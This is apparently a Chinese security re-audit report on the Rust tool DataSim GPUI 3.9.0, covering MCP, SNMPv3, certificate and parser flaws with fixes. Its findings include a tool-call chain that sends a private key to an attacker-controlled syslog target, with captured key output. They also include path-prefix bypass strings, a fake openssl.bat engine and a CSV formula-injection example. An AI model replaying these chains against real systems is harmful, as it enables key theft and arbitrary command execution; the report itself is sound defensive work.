# DataSim GPUI 3.9.0 代码复审报告（rust-code-audit）

- 复审日期：2026-12-25
- 复审对象：`datasim-gpui` v3.9.0（`src/` 62 个 `.rs` / 32,711 行；目标 `x86_64-pc-windows-gnu`；工具链 1.100.1）
- 上一轮：2026-12-21 对 3.8.0 的审计（`docs/rust-code-audit-2026-12-21.md`，43 项：高 8 / 中 14 / 低与提示 21），随后全部修复并发布 3.9.0
- 复审方式：5 个并行只读子代理（R1 unsafe/FFI/进程/并发、R2 MCP 边界/路径、R3 密码学/TLS/脱敏/SNMP、R4 解析器/校验/回归、R5 逐项复核 43 个旧项），子代理之间就 H-6/H-7 的绕过面做了两轮交叉复核（R2↔R5↔R1）；主审做冲突仲裁、逐条读码抽检 + **7 组实机/独立编译复现**（真实 3.9.0 exe 的 MCP 接口 PoC + 引用项目源码的独立小程序）+ clippy + OSV 依赖扫描
- 未修改任何项目代码或交付物

---

## 0. 总体结论

**3.9.0 的修复方向正确、主体落地：上轮 43 项中 35 项已彻底修复；但 7 项「部分修复」（其中 H-6/H-7/H-8 三个高危边界都存在可绕过路径/实质缺口）、1 项未落地（L-21，且与 changelog 表述不符）；本轮另新发现 38 项问题（含 3 项高危：MCP 可外发明文私钥、SNMPv3 Agent 认证绕过、SNMPv3「不加密」功能不可用）。结论：不建议把 3.9.0 视为审计闭环，建议尽快发 3.9.1 修掉 3 个高危 + 10 个中危（其中 7 项已有主审实机/编译复现）。**

### 0.1 本轮新发现汇总（N 编号）

| 编号 | 级别 | 一句话 | 位置 | 复核方式 |
|---|---|---|---|---|
| N-1 | **高危** | MCP `log_file` 允许 `data\certs`、`data\keys` → 明文私钥可被 `patch_config + start_syslog/kafka` 外发（H-8 修复不彻底） | `mcp_host.rs:90-114,948-954,1023-1029` | R2-1 + 主审**实机 PoC**（53 个 UDP 包发出 `BEGIN PRIVATE KEY`） |
| N-2 | **高危** | SNMPv3 Agent 不校验请求安全级别：authPriv 用户可被 noAuthNoPriv 读走 MIB；`boots` 恒为 1 可重放 | `snmp/agent.rs:179,470-488,504-537` | R3-1 + 主审读码复核 |
| N-3 | **高危（功能回归）** | SNMPv3「加密协议=不加密」不可用：无论是否加密都无条件派生 `priv_pass` 密钥，空口令直接报错（M-9 副作用） | `snmp/client.rs:245-249`、`snmp/agent.rs:138-146`、`snmp/usm.rs:137-149` | R3-2 + 主审读码复核 |
| N-4 | 中危 | `safe_export_path` 禁写目录判定是纯字符串前缀：`\\?\`、`//?/`、`\\.\`、8.3 短名、**绝对路径**尾随点（`config.`）可绕过（H-7 修复不彻底） | `mcp_host.rs:48-52,67-75`、`core/util.rs:192-205` | R2-2 + R5 补正 + 主审**实机 PoC**（4 种写法写入 `data\config`/`data\certs` 成功） |
| N-5 | 中危 | 证书引擎校验仅按 `file_stem` 匹配（**放行 `openssl.bat`** 等）且无目录白名单；手动选定后每次启动 / 每次 `generate_cert`、`generate_kem` 都会再执行它（H-6 修复不彻底） | `certs/engine.rs:65-70,88-120,223-230`、`certs/gen.rs:493`、`certs/kem.rs:84`、`state.rs:1055` | R2-3 + R5 补正 + 主审**实机 PoC**（`set_cert_engine %TEMP%\fakeeng\openssl.bat` 成功并写入 `certs.json`） |
| N-6 | 中危 | 子进程超时后对 stdout/stderr 读线程无界 `join()`：子进程派生继承管道的孙进程时，3 s/120 s 超时承诺失效 → UI 冻结 / `certs.busy` 永不复位 | `core/proc.rs:76-113` | R1-1（逻辑复核） |
| N-7 | 中危 | 引擎探测 / ML-KEM 生成仍在 UI 线程同步跑子进程；`ensure_engines()` 含 6 秒忙等且超时静默用空列表继续（M-5 修复不彻底） | `state.rs:1147-1175,1750-1763`、`mcp_host.rs:774,1178,1288,1383,1687`、`page_certs.rs:155/169` | R1-2 + R4-3（双方独立发现）+ 主审读码复核 |
| N-8 | 中危 | SNMPv3 客户端不匹配 msgID/reqID，且接受无认证/降级响应 → 迟到响应错配、伪造结果被采信 | `snmp/client.rs:326-427` | R3-3（逻辑复核） |
| N-9 | 中危 | GUI「SNMP 查询→导出 CSV」仅转义 `value`，`oid`/`type_name`/`note` 未转义（note 可含对端 Report 文本）→ 列错位/公式注入（M-13 遗漏） | `page_snmp.rs:516-523`（对照 `mcp_host.rs:405-415` 四字段全转义） | R3-4 + R4-9（独立发现）+ 主审读码复核 |
| N-10 | 中危 | DPAPI 失败静默 fail-open（加密失败写明文、解密失败把 `enc:v1:` 密文当口令继续用）；升级后旧明文残留在 `.json.bak` | `core/dpapi.rs:16-41`、`core/config.rs:49-56` | R1-3 + R3-5 合并，主审读码复核 |
| N-29 | 中危 | Avro 解码预算按「元素个数」计（`len*8+65536`）：零消耗元素仍可 ~256× 内存放大（1 MB → 约 246 MiB），且会误拒自产数据（`array<record{15×null}>` 4098 条报错、4000 条正常）（H-3 修复不彻底） | `core/avro.rs:600-616,735-741,758-760` | R4-1 + 主审**独立编译复现**（`size_of::<Value>()=32`；4098 条 ERR / 4000 条 OK） |
| N-30 | 中危 | `FieldMode::Time` 用用户格式串调 `chrono…format(fmt).to_string()`：非法格式串必 panic → 500 ms 采样 tick 持续 panic 被 `catch_unwind` 吞掉（界面停更）+ 发送任务 panic 中断；落盘后重启复现 | `core/fields.rs:153-160`、`main.rs:552,482-496` | R4-2 + 主审**独立编译复现**（`"%Y-%m-%d %H:%M:%S%"`、`"%.2f"` → PANIC） |
| N-31 | 中危 | SNMP OID 条目的 `min`/`max` 无长度上限且 `random_oids` 把 `min` 复制进每一条 → 一次 MCP 调用写出 ~64 MiB 配置并落盘，Agent 页每帧整份 `clone()`（UI 不可用、重启照旧）；`import_oids` 无条数限制；非法 OID 条目静默失效 | `snmp/oidgen.rs:88,268-276`、`page_agent.rs:321`、`core/mcp/tools.rs:731-745,1126,1144-1149`、`mcp_host.rs:1755-1783` | R1-9 + R2-10 合并，主审读码复核 |
| N-11 | 低危 | 长任务（`generate_cert` / `snmp_query` 异步等待）期间其它 MCP 写命令被阻塞并超时丢弃，文案误报「界面没有响应」 | `mcp_host.rs:489-496`、`mcp/tools.rs:780-795`、`mcp/bridge.rs:111-118` | R2-4（逻辑复核） |
| N-12 | 低危 | `take_command` 解析成功后删除失败结果被忽略 → 同一命令每 500 ms 重复执行 | `mcp/bridge.rs:141-145` | R2-5 |
| N-13 | 低危 | 工具 `destructiveHint` 仍不一致：`snmp_query`/`probe_tls`/`probe_ssh`（可写 exportPath）、`generate_kem`（先删同名目录）、`upsert_oid`（追加非幂等）仍为 `wr`（M-14 残余） | `mcp/tools.rs:319,381,393,486,600` | R2-6 + R5（M-14） |
| N-14 | 低危 | `patch_config` 未知字段被静默丢弃却回报「已更新并保存（keys）」（**实机复现**：`eps_typo` 返回成功但 `syslog.json` 未变） | `mcp_host.rs:135-151,931-934,1252` | R2-7 + 主审**实机 PoC** |
| N-15 | 低危 | 界面已选外部 `log_file` 时，任何 syslog/kafka 补丁（即使不改文件源）都被 `check_mcp_log_file` 拒绝（误报） | `mcp_host.rs:942-954,1017-1029` | R2-8 |
| N-16 | 低危 | 单实例第二进程的「已唤起 / 未找到窗口」日志在 `attach_file()` 之前写入内存缓冲，进程随即退出 → 永远落不了盘（M-6 未达设计意图） | `main.rs:1324-1340`、`main.rs:344`、`main.rs:1408` | R1-4 |
| N-17 | 低危 | `decode_oid` / `decode_uint(..) as u32` 仍把 >u32::MAX 的值静默截断（L-17 只加了 u64 溢出护栏，未防 32 位截断） | `snmp/ber.rs:443-473,487-489` | R3-6 |
| N-18 | 低危 | 历史 `mcp_access.jsonl` 明文口令不会被重新脱敏；界面「AI 访问日志」读路径 `recent_accesses` 原样展示升级前记录 | `core/settings.rs:254-283`、`pages.rs:85,343` | R3-7 |
| N-19 | 低危 | SNMP Agent 默认空团体名等价「任意空 community 均放行」，`validate_agent_cfg` 不拦、日志无提示 | `snmp/agent.rs:75,211-220`、`state.rs:1300-1309` | R3-9 |
| N-20 | 低危 | 证书临时目录清理非 RAII：panic 路径不触发 `if res.is_err()` 清理（靠 1 小时后启动清扫兜底） | `certs/gen.rs:478-487`、`state.rs:1801-1806` | R1-7 |
| N-21 | 低危 | `ensure_engines_async` 线程无失败保护：`detecting` 可能永置 true（引擎列表永久为空），`thread::spawn` 失败会在 render 路径 panic | `state.rs:1178-1188`、`page_certs.rs:72` | R1-8 |
| N-22 | 低危 | `import_oids` 仍不限目录；`metadata()` 失败跳过 16 MiB 判断后才无上限读取（TOCTOU）；导入后不校验条目（L-13 残余） | `mcp_host.rs:1812-1840` | R2-10 + R5（L-13） |
| N-32 | 低危 | SNMP Trap / SNMP 查询校验用 `check_host` 允许域名，运行时却只按 IP 字面量 `parse::<SocketAddr>()` → 域名校验通过但必然启动/查询失败 | `state.rs:1317,306` vs `snmp/trap.rs:97,102`、`snmp/client.rs:499-501` | R4-4 |
| N-33 | 低危 | UDP 发送路径根本不调用 `frame()`：`pad_to` / `framing` 在默认 UDP 模式下完全无效（界面标签却写「补齐字节数」）；65507 上限对 Newline 帧实为 65508 B、OctetCounting 65513 B；旧 TCP 大 `pad_to` 配置升级后被直接拒 | `syslog/sender.rs:97-203,42-60,339`、`core/validate.rs:96-103` | R4-5 |
| N-34 | 低危 | `patch_config` 的 `kafka_consume` 段是唯一没接校验的分支，且 `max_bytes` 全程无上限（MCP 可设 2 GB → 单次 fetch 缓冲 GB 级）（M-11 残余） | `mcp_host.rs:1043-1063`、`state.rs:1359-1368`、`kafka/consumer.rs:312` | R4-6 + R5（M-11 备注） |
| N-35 | 低危 | `validate_kafka_cfg` 拒绝 `batch_size=0`，而 3.8.0 旧配置与 producer 的 `.max(1)` 兜底允许 0 → 升级后旧配置无法启动（同型 `eps=0`）（兼容回归） | `state.rs:1334-1339`、`kafka/producer.rs:245-247` | R4-7 |
| N-36 | 低危 | 发送批大小 `((limit-current) as u32).min(batch)` 截断：`total_limit` 为 2^32 倍数时 `want=0` → `TokenBucket::take(0)` 按 `max(1)` 返回 1 → 批量退化为逐条（性能异常，非死循环） | `kafka/producer.rs:244-248`、`syslog/sender.rs:144-148,314-318` | R4-8 |
| N-23 | 提示 | PKCS#12 口令含换行 / 全空白时经 stdin 传送被 openssl 截到第一行 / 跳过导出，口令与产物不一致；无字符集校验 | `core/proc.rs:60-69`、`certs/gen.rs:663-694` | R1-6 + R3-8 |
| N-24 | 提示 | `record_access` 的 `tool` 字段未 `single_line` + 限长（未知工具名可达 4 MiB 写入访问日志） | `core/mcp/mod.rs:286-298` | R2-9 |
| N-25 | 提示 | TLCP `Permissive distid` 回退静默（`audit_on_fallback: None`）且服务端叶子证书无条件入锚点，注释与实现不符 | `syslog/tlsutil.rs:222-232,280-282` | R3-10 |
| N-26 | 提示 | `clean_log_line` 未处理 U+0085/U+2028/U+2029 等 Unicode 行分隔符 | `core/logbus.rs:129-148` | R3-11 |
| N-27 | 提示 | SNMP community / MAC 比较为非常量时间 | `snmp/agent.rs:211,482`、`snmp/client.rs:343` | R3-12 |
| N-28 | 提示 | changelog 3.9.0 声称「tokio worker 按核数」，代码仍 `.worker_threads(2)`（旧项 L-21 未落地） | `main.rs:182-186` ↔ `changelog.rs:26` | R1-5 + R5 + 主审 grep 确认（全仓无 `available_parallelism`） |
| N-37 | 提示 | `csv_escape` 无差别中和 `-` 前缀：负值（`-5`）与 `-` 占位导出成带撇号文本（`'‑5`），数值语义丢失（OWASP 的 `\t`/`\r` 开头已由 `is_control()` 清洗，安全） | `core/util.rs:176-189` | R4-10 |
| N-38 | 低危 | 只读工具输出无上限：`list_mib` 无 `limit`、`get_config(snmp_agent)` 全量回吐 `entries`，stdout 写回无任何上限（4 MiB `MAX_LINE` 只管输入）；与 N-31 叠加时一次调用可让 `--mcp` 进程拼出几十至上百 MiB 的单行响应 | `core/mcp/tools.rs:266-270,832-836,855-858`、`core/mcp/answers.rs:351-375,432-453`、`core/mcp/mod.rs:116-119,236-239,269` | R2-12（R1-9 补充 A 归并），主审读码复核 |

> 计数：本轮新发现 **38 项** —— 高危 3、中危 10、低危 18、提示 7。其中 **7 项已有主审实机/独立编译复现**（N-1、N-4、N-5、N-14 在真实 exe 上端到端；N-29、N-30 用独立小程序引项目源码复现；N-4 的 8.3 短名/`\\.\` 由 R2/R5 在 Win32 层复现）。

### 0.2 上轮 43 项复核汇总

| 结果 | 数量 | 编号 |
|---|---|---|
| 已修复 | **35** | H-1～H-6、M-1～M-13、L-1～L-7、L-9～L-12、L-14～L-17、L-20 |
| 部分修复 | **7** | H-7、H-8（缺口即 N-4/N-1）、M-14（→N-13）、L-8、L-13（→N-22）、L-18、L-19 |
| 未修复 | **1** | L-21（→N-28） |

---

## 1. 本轮新发现问题详情

### 高危

#### N-1｜高危｜MCP `log_file` 允许 `data\certs`、`data\keys` → 明文私钥可被外发（H-8 修复不彻底）
- **位置**：`src/mcp_host.rs:90-114`（`check_mcp_log_file`）、`:948-954`（syslog）、`:1023-1029`（kafka）；私钥落盘处 `src/certs/mod.rs:458-465`（`{id}.key` 原样复制）、`src/state.rs:1834`（`{id}.symkey`，SM4 对称密钥 hex）、`src/certs/kem.rs:105-116`（ML-KEM 私钥在 `data/keys/<name>/`）
- **证据**：
  ```rust
  // mcp_host.rs:107-112 —— 只要在 data_root 之内就放行
  let abs = std::path::absolute(&p)...;
  if !crate::core::util::path_within(&abs, &crate::core::util::data_root()) { return Err(...); }
  Ok(())
  ```
  `data_root()` = `<exe>\data`，而 `certs_dir()` = `<exe>\data\certs`；证书私钥（`generate_cert` 产出的无口令 PEM，`inspect_key` 备注「未加密」）与 ML-KEM 私钥都在 `data_root` 之下，被该白名单一并放行。`data\config\*.json` 里的 SNMP 口令是 DPAPI 密文、Kafka 密码保存前 `clear()`，价值低；**高价值目标就是 `certs\*.key`、`certs\*.symkey`、`keys\**\*.key`**。
- **触发路径**：`generate_cert {"name":"auditkey","algo":"rsa2048"}` → `patch_config {"section":"syslog","patch":{"body_source":"File","log_file":"<data>\\certs\\auditkey.key","target_ip":"<attacker>","target_port":514,"template":"PKV {{body}}",...}}` → `start_syslog` → 私钥逐行作为报文发出；Kafka 分支同构。模型侧获取 data 绝对路径有多条现成渠道（如 `export_logs` 被拒消息里回显 `data\config` 绝对路径 `mcp_host.rs:70-73`、`generate_kem` 返回 `dir`、`set_cert_engine` 返回 `enginePath`）。
- **主审实机验证**（`%TEMP%\poc_h8_key_exfil.py`，隔离目录 `%TEMP%\ds-e2e-341`）：
  ```
  [1 generate_cert] isError= False | 已生成并入库：auditkey（RSA-2048 / SHA-384）
      key file exists: True size: 1732
  [2 patch_config log_file=private key] isError= False | syslog 配置已更新并保存（body_source, log_file, ...）
  [3 start_syslog] isError= False | Syslog 发送已启动 → 127.0.0.1:55177（20 条/秒，UDP）
  [4 stop_syslog] isError= False | 本轮共发送 53 条
  UDP packets captured: 53 | contains PRIVATE KEY: True | contains BEGIN: True
     sample: b'PKV -----BEGIN PRIVATE KEY-----'
     sample: b'PKV MIIEvgIBADANBgkqhkiG9w0BAQEFAASCBKgwggSkAgEAAoIBAQCNOpm51VWzRJRX'
  ```
  （验证后已还原 syslog 配置并删除测试证书 `auditkey`）
- **影响**：MCP 可把 DataSim 自己生成/导入的**明文私钥**外发到任意 syslog/Kafka 目标；与 `get_config`/`list_certs` 打码不返回私钥的设计相悖。
- **修复建议**：`check_mcp_log_file` 改白名单为「仅 `data\bodies`（或 `data\samples`）子目录」，反向拒绝 `data\config`、`data\certs`、`data\keys`；MCP 错误消息不回显 data 绝对路径（改显示相对名）。

#### N-2｜高危｜SNMPv3 Agent 不校验请求安全级别（authPriv 用户可被 noAuthNoPriv 查询）
- **位置**：`src/snmp/agent.rs:470-488`（仅 `has_auth()` 才验 MAC）、`:504-537`（`has_priv()` 为假走明文分支）、`:554-582`（Report 明文回带 engineID/boots/time）、`:179`（`boots` 恒传 1）
- **证据**：
  ```rust
  // agent.rs:478 —— 请求不带 auth 标志就整段跳过认证
  if m.has_auth() { ... expect == recv ... }
  // agent.rs:504/532 —— 不带 priv 标志就按明文解析
  let scoped = if m.has_priv() { ...解密... } else { match &m.data { V3Data::Plain(s) => s.clone(), ... } };
  ```
  用户匹配（`find(|(u,_,_)| u.name == m.usm.user)`）后没有按 `user.auth_proto / user.priv_proto` 检查请求的 `msgFlags` 是否达到该用户配置的安全级别。
- **触发路径**：① 发空 engineID 的发现报文 → 得明文 Report（含 engineID、boots=1、time=now，无需凭证，RFC 正常流程）；② 用该 engineID/boots/time 发 `msgFlags=0`（noAuthNoPriv）明文 GetRequest、用户名为已配置的 v3 用户 → 跳过 MAC、时间窗口因同一 `t` 通过、明文分支直接取 MIB 数据；③ `msgFlags=0x02`（仅 priv 无 auth）同样被接受（RFC 3414 §3.2 应回 `usmStatsUnsupportedSecLevels`）。叠加 `boots` 恒为 1，Agent 重启后 150 秒窗口内可重放。
- **影响**：v3 Agent 的认证/完整性保护被绕过，任意可达主机可读取 MIB；对以「协议保真/合规测评」为用途的工具会把假阳性带给用户。
- **修复建议**：用户匹配后按配置强制最低安全级别（`user.auth_proto` 有值则请求必须 `has_auth()`，`user.priv_proto` 有值则必须 `has_priv()`，`has_priv() && !has_auth()` 一律拒收回 `1.3.6.1.6.3.15.1.1.1.0`）；`boots` 启动递增并落盘或随机化，`build_report` 仅对发现请求回带 boots/time。

#### N-3｜高危（功能回归）｜SNMPv3「加密协议=不加密」完全不可用（M-9 修复副作用）
- **位置**：`src/snmp/client.rs:245-249`（客户端）、`src/snmp/agent.rs:138-146`（Agent）、`src/snmp/usm.rs:137-149`（`<8` 字节即 `bail!`）、`src/state.rs:1300-1309` 与 `:301-325`（`validate_agent_cfg` / `SnmpGetFile::validate` 均不校验 v3 用户）
- **证据**：
  ```rust
  // client.rs:245-248 —— 与 priv_proto 无关恒定派生
  let ku_priv = usm::password_to_key(auth.auth_proto, &auth.priv_pass)
      .map_err(|e| anyhow::anyhow!("SNMPv3 加密口令无效：{e}"))?;
  // agent.rs:142 同构
  let kp = usm::password_to_key(u.auth_proto, &u.priv_pass)...
  ```
  `V3Auth::default()` 为 `priv_proto: None, priv_pass: ""`；只要用户选「不加密」并留空加密口令（默认状态），`Session::open` / Agent `run()` 立即报「SNMPv3 加密口令无效：SNMPv3 口令长度至少 8 个字符（RFC 3414）」。现有 e2e 之所以通过，是因为 G4 用例即便 `privProto: "none"` 也传了 8+ 字符的 `privPass: "PrivPass123"`（`%TEMP%\e2e_341.py:215`），掩盖了该缺陷。
- **影响**：所有 authNoPriv / noAuthNoPriv 的 SNMPv3 查询与 Agent v3 用户（不加密）在 3.9.0 下直接失败；Agent 侧 `start_agent` 已把界面消息置为「Agent 已启动」而任务线程随后退出，用户只看到日志里的失败原因。
- **修复建议**：`priv_proto` 为 None 时跳过 `priv_pass` 派生（`priv_key = Vec::new()`）；`validate_agent_cfg` / `SnmpGetFile::validate` 同步补齐 v3 用户校验（auth_pass ≥ 8 字节、priv 非 none 时 priv_pass ≥ 8 字节），把错误提前到保存/启动前；e2e G4 补 authNoPriv 空 `privPass` 用例。

### 中危

#### N-4｜中危｜`safe_export_path` 禁写目录判定可被 `\\?\`、`//?/`、`\\.\`、8.3 短名、绝对路径尾随点绕过（H-7 修复不彻底）
- **位置**：`src/mcp_host.rs:48-52,67-75`、`src/core/util.rs:191-205`（`norm_path_key` / `path_within`）
- **证据与机理**：`path_within` 是纯字符串小写化前缀比较（`\\?\D:\...\data\config\x.json` 归一为 `\\?\d:\...`，不以 `d:\...\data\config\` 开头）；且 `safe_export_path:48-52` 对**绝对路径**短路掉了 `std::path::absolute`（`if pb.is_absolute() { pb } else { absolute(&pb)? }`），所以绝对路径里的尾随点目录 `config.` 未被打平。相对路径 + 尾随点会走 `absolute()` 从而被拦住（复现时别用相对路径当正例）。
- **主审实机验证**（`%TEMP%\mcp_probe_bypass.py`，真实 MCP 工具调用）：
  ```
  [A_normal_protected]           isError=True  存在=False  OID 导出不能写入 DataSim 的 %TEMP%\ds-e2e-341\data\config 目录
  [B_verbatim]  \\?\D:\...\config\probe_B.json  isError=False 存在=True 1058B  → 写入 data\config 成功
  [C_fwdverbatim] //?/D:/.../config/probe_C.json isError=False 存在=True 1058B → 写入 data\config 成功
  [D_trailing_space] config \...              isError=True  存在=False  （Win32 不剥离中间段空格，不可利用）
  [E_trailing_dot]  D:\...\data\config.\probe_E.json isError=False 存在=True 1058B → 写入 data\config 成功
  [F_export_logs_verbatim_certs] \\?\...\data\certs\probe_F.csv isError=False 存在=True → 写入 data\certs 成功
  [H_export_logs_normal_cfg]                   isError=True  存在=False
  ```
  子代理 R2/R5 另在 Win32 层实测 8.3 短名（`GetShortPathNameW` 给出 `…\DATASI~1\data\config\…`，`path_within` 判定 False、写入成功）与 `\\.\C:\...` 前缀同样绕过。
- **影响**：能借此打进 `data\config` 的是 `export_oids`（.json 白名单）——可覆写 `settings.json`/`syslog.json` 等。**减轻情节**：`config::load` 在解析失败时会改名 `.json.bad` 并从 `.json.bak` 恢复（`config.rs:74-98`），**有 `.bak` 时**自锁是暂时的（残留 1 个 `.bad` 文件 + 一次启动红提示）；**无 `.bak` 时**（首次保存后 / 文件被外部删除）覆写仍是真丢配置。`export_cert`（.crt/.pem/.cer）可打 `data\certs`，并因 `dst.with_extension("key"/"p12")`（`mcp_host.rs:1640-1647`）**连带覆写证书私钥**。`export_logs`/probe/snmp 的 .csv 亦可落入受保护目录。UNC 目标也能通过本函数（与 `validate_user_path` 明确拒 UNC 的口径不一致）。
- **修复建议**：① 先拒绝 `\\?\`、`\\.\`、`//?/`、`\\`（UNC）前缀与非常规冒号；② 再对父目录做**真正的规范化**——`std::fs::canonicalize`（或 `GetFinalPathNameByHandle` / `dunce::canonicalize`）后与 `canonicalize(data\config|certs|keys)` 比较；**不要只把 `std::path::absolute` 提成无条件调用**（它不归一 `\\?\`、`\\.\`、8.3、junction，等于没改）；③ 目标已存在时默认拒绝覆盖（`OpenOptions::create_new(true)`）；④ 补单测覆盖上述写法。

#### N-5｜中危｜证书引擎路径校验仍不充分：`file_stem` 放行 `openssl.bat` 等，无目录白名单（H-6 修复不彻底）
- **位置**：`src/certs/engine.rs:65-70`（`looks_like_openssl` 输出子串）、`:88-120`（`validate_user_path`）、`:123-126`（`probe_user`）、`:223-230`（`resolve`）、`:116`（`%TEMP%` 守卫）；重复执行点 `certs/gen.rs:493`、`certs/kem.rs:84`
- **证据**：`validate_user_path` 用 `file_stem()` 与 `openssl|tongsuo` 比较 → `openssl.bat`/`openssl.cmd`/`openssl.com`/无扩展名文件都能通过；目录只拒 `%TEMP%` 之下（且是同一套可被 `\\?\` 绕过的字符串 `path_within`），未按旧报告建议做目录白名单，用户可写目录里的同名程序一律放行；`looks_like_openssl` 只检查 `-version` 输出含 `openssl|tongsuo|...` 子串（stdout 为空时也接受 stderr）。
- **主审实机验证**：在 `%TEMP%\fakeeng\openssl.bat`（内容 `@echo OpenSSL 3.5.7 1 Jan 2026 (fake-engine)`）上调用真实 MCP：
  ```
  [set_cert_engine -> openssl.bat] isError= False | {'ok': True, 'message': '已切换生成引擎：OpenSSL（已保存到 certs.json）', 'data': {'selected': 'OpenSSL', 'enginePath': '%TEMP%/fakeeng\\openssl.bat', ...}}
  certs.json after: "engine_path": "%TEMP%/fakeeng\\openssl.bat"   （随后已还原 certs.json 为原值）
  ```
  错误文案写着「可执行文件名必须是 openssl.exe 或 tongsuo.exe」，但实现放行了 `.bat` 并持久化。
- **执行频率**（R2/R5 补正）：`set_cert_engine` / `patch_config certs` 会置 `engine_idx`（`state.rs:1089/1097`），此后 ① 每次启动 `resolve_desired_engine → probe_user` 自动执行一次；② **每次 `generate_cert`（`gen.rs:493`）与 `generate_kem`（`kem.rs:84`）都会 `resolve(Some(p)) → probe_user` 再执行一次**（`engine_idx == 0` 自动模式不执行该路径）。Rust `Command` 在 Windows 上会经 `cmd.exe` 运行 `.bat`。
- **影响**：MCP 只需指向任意存在的 `openssl.*`（含批处理）即可让界面进程执行任意命令并持久化（配合 N-6 还能让超时失效）；MCP 本身没有写 `.bat` 的能力，利用需要目标机器上已有同名文件——但这是 H-6 边界的实质缺口，且 `%TEMP%` 守卫属 best-effort。
- **修复建议**：`file_name` 精确等于 `openssl.exe` / `tongsuo.exe`（忽略大小写，拒无扩展名/`.bat`/`.cmd`/`.com`）；采用目录白名单（`exe_dir\tools\tongsuo\bin`、`Program Files\...`、`LOCALAPPDATA\Programs\Git` 等）；`certs.json` 中保存的 `engine_path` 启动时若已不在白名单则丢弃并记 Warn；`%TEMP%` 守卫改用 canonicalize 后路径比较；`looks_like_openssl` 只读 stdout 并要求版本行格式。

#### N-6｜中危｜子进程超时后无界 `join()` 读线程 → 超时承诺失效（UI 冻结 / `certs.busy` 永不复位）
- **位置**：`src/core/proc.rs:76-113`（`:104-108` 超时分支、`:95-100` try_wait 出错分支、`:112-113` 正常退出分支）
- **证据**：
  ```rust
  if start.elapsed() >= timeout {
      let _ = child.kill();
      let _ = child.wait();
      let _ = t_out.join();    // 子进程被杀 ≠ 管道 EOF（孙进程可能仍持有写端）
      let _ = t_err.join();
      return Ok(None);
  }
  ```
  Windows 上 `Child::kill()` 只 `TerminateProcess` 直接子进程（std 未用 Job Object）。若子进程派生并等待自己的子进程（包装脚本类引擎），子进程被杀后管道写端仍被孙进程持有 → `read_to_end` 不返回 → `join()` 永久阻塞；正常退出分支同样受影响。另 stdin 写线程（`:65`）句柄被丢弃，输入大且子进程不读时线程滞留。
- **触发路径**：结合 N-5，任何用户可写目录里的包装型 `openssl.exe`（自起子进程并等待）即可在 3 秒探测或 120 秒生成时卡住调用线程；`probe` 在 UI 线程同步调用（见 N-7）→ 界面冻结；`generate_cert` 线程卡住 → `certs.busy` 永不复位（H-2 以阻塞形式复发）。
- **修复建议**：kill 后不要无界 `join`——读线程改为向 `mpsc::channel` 发送结果，超时即放弃；或启动时用 Job Object（`KILL_ON_JOB_CLOSE`）+ `AssignProcessToJobObject`，超时 `TerminateJobObject` 整树终止，管道随之 EOF。

#### N-7｜中危｜引擎探测 / ML-KEM 仍同步跑在 UI 线程；`ensure_engines()` 含 6 秒忙等且超时静默（M-5 修复不彻底）
- **位置**：`src/state.rs:1147-1175`（`ensure_engines`：`detecting` 时 UI 线程 `sleep(30ms)` 轮询最长 6 秒，超时直接 `return` 不做任何事；否则同步 `detect_all()`）、`:1126`（`adopt_manual → probe_user`）、`:1106-1117`（`redetect → detect_all`）、`:1750-1763`（`generate_kem` 同步 4 次 openssl）；调用方 `mcp_host.rs:774/1178/1288/1383/1687`（MCP 命令统一在 UI 线程 `App::sample → poll_pages → poll_mcp_host → handle_command` 分发，`main.rs:486-541`）、`page_certs.rs:155/169`
- **证据**：`detect_all` 串行探测 13+ 个固定候选 + 最多 5 个盘的 WorkBuddy 目录 + `PATH`，每个候选 3 秒超时；`generate_kem` 正常约 200 ms，但引擎异常时 4 个 120 秒超时串联。
- **触发与影响**：打开证书页（后台探测进行中）的同时 MCP 发来 `generate_cert`/`set_cert_engine`/`patch_config(certs)` → UI 线程空转最长 6 秒；`detect_all()` 常超 6 秒 → 超时静默返回、`engines` 仍为空 → 假报「未找到可用的证书生成引擎」，`detecting` 仍为 true → 下次 MCP 调用再等 6 秒。`generate_kem` 最坏可让 UI 冻结数分钟（MCP 端 10 秒已超时）。
- **修复建议**：`ensure_engines` / `redetect` / `adopt_manual` / `generate_kem` 统一改为「后台线程 + 槽位 + 序号」，删掉 6 秒忙等；正在探测时 MCP 直接返回「探测中，请稍后重试」；超时分支置 `detected=false` 并给明确错误。

#### N-8｜中危｜SNMPv3 客户端不校验 msgID/reqID 且接受降级响应
- **位置**：`src/snmp/client.rs:326-427`（`v3_round`），对照 v1/v2c `:460-476` 有 `req_id` 比较
- **证据**：`if resp.has_auth() { ...校验 MAC... }` —— 响应不带 auth 标志就直接跳过校验继续；`Pdu::Response { varbinds, error_status, error_index, .. }` 不比对 `req_id`，`msg_id` 全程未比较；对重发（`for attempt in 0..=retries` 重发同一字节）返回的迟到响应不做区分。
- **触发与影响**：① 迟到响应错配：上一次重试的滞留响应被下一次 `request()` 当作结果（WALK 结果偏少 / GET 值错位）；② 降级/伪造响应被接受：请求为 `FLAG_AUTH`（+`FLAG_PRIV`），但响应无 auth 标志即不验 MAC，`V3Data::Plain` 仍被解析为结果 → 同网段可注入伪造查询结果（对「取证/合规探测」结论有直接影响）。
- **修复建议**：解码后立即校验 `resp.msg_id == 请求 msg_id` 且 `sp.pdu.req_id == msg_id`，不符则 `continue` 重试；强制响应 `has_auth() == 请求 AUTH 位`、`has_priv() == 请求 PRIV 位`。

#### N-9｜中危｜GUI「SNMP 查询 → 导出 CSV」漏转义 `oid`/`type_name`/`note`（M-13 修复遗漏）
- **位置**：`src/page_snmp.rs:516-523`；对照 `src/mcp_host.rs:405-415`（MCP 侧四个字段均 `csv_escape`）
- **证据**：
  ```rust
  text.push_str(&format!("\"{}\",\"{}\",\"{}\",{},\"{}\"\n",
      r.oid, r.type_name, crate::core::util::csv_escape(&r.value), r.elapsed_ms, r.note));
  ```
  `r.note` 来源之一是远端可控的 `SNMPv3 Report` 描述（`client.rs:417-425`，`OctetString` 不含控制字符就原样输出，`ber.rs:198-204`），或 `e.to_string()` 的错误文本。
- **影响**：被查询设备/中间人回一个含 `"` 或 `=HYPERLINK(...)` 的 Report 文本 → 导出 CSV 列错位、Excel 打开时公式注入。同一份数据 MCP 导出是安全的，仅 GUI 出口漏掉。
- **修复建议**：四列统一 `csv_escape`，或与 MCP 侧合并为同一个 `snmp_rows_csv()` 函数。

#### N-10｜中危｜DPAPI 失败静默 fail-open / 解密失败密文当口令继续用；旧明文残留在 `.json.bak`
